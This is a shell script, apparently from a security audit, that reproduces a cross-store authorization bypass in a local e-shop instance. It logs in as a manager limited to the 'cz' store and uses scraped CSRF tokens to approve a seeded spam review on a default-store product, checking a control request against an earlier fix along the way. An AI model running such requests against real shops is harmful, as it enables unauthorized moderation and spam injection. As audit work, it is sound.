#!/bin/sh
# R72 #3 sibling: a manager granted only the "cz" store (catalog_scope "default", shared with the default store) moderates
# reviews of the default store's products (product_reviews has no store; 'reviews' is missing from adminCatalogWriteAllowed()).
# Control: the same manager's products bulk action is refused by the R72 fix.
W=/tmp/claude-0/-home-user-BareBonesEshop/0d748840-4251-5787-841e-a11f82aad9b2/scratchpad/r73/secC; P=18601; J=$W/out/czmgr.jar; DB=$W/bareboneseshop-private/db/shop.sqlite
q() { php $W/scripts/q.php $DB "$1"; }
PID=$(q "select id from products where store_id='default' and status='active' order by id limit 1" | grep -o '[0-9]*')
q "delete from product_reviews where title='R73 review'" >/dev/null
q "insert into product_reviews (product_id, author_name, rating, title, body, status) values ($PID, 'Spam', 5, 'R73 review', 'Buy cheap pills at https://spam.example', 'pending')" >/dev/null
RID=$(q "select id from product_reviews where title='R73 review'" | grep -o '[0-9]*')
rm -f $J
T=$(curl -s -c $J -b $J http://127.0.0.1:$P/admin.php | grep -o 'name="csrf_token" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"//')
curl -s -c $J -b $J -o /dev/null -w "login %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode admin_login=1 --data-urlencode admin_username=r73czmgr --data-urlencode admin_password=R73-czmanager-password http://127.0.0.1:$P/admin.php
curl -s -c $J -b $J -o /dev/null -w "open default store: %{http_code}\n" "http://127.0.0.1:$P/admin.php?p=reviews&store=default"
curl -s -c $J -b $J -o /dev/null -w "switch to cz: %{http_code}\n" "http://127.0.0.1:$P/admin.php?p=reviews&store=cz"
T=$(curl -s -c $J -b $J "http://127.0.0.1:$P/admin.php?p=reviews" | grep -o 'name="csrf_token" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"//')
echo "control (R72 fix) - bulk archive of product $PID from cz:"
curl -s -c $J -b $J -o /dev/null -w "  POST %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode "bulk_action=archive" --data-urlencode "product_ids[]=$PID" "http://127.0.0.1:$P/admin.php?p=products&action=bulk"
q "select id, status from products where id=$PID"
echo "review $RID of default product $PID before: $(q "select status from product_reviews where id=$RID")"
curl -s -c $J -b $J -o /dev/null -w "  approve POST %{http_code}\n" --data-urlencode "csrf_token=$T" --data-urlencode "review_id=$RID" "http://127.0.0.1:$P/admin.php?p=reviews&action=approve"
echo "after: $(q "select status from product_reviews where id=$RID")"
SLUG=$(q "select slug from products where id=$PID" | sed 's/.*"slug":"\([^"]*\)".*/\1/')
echo "default storefront product page shows it: $(curl -s "http://127.0.0.1:$P/product/$SLUG" | grep -c 'spam.example')"
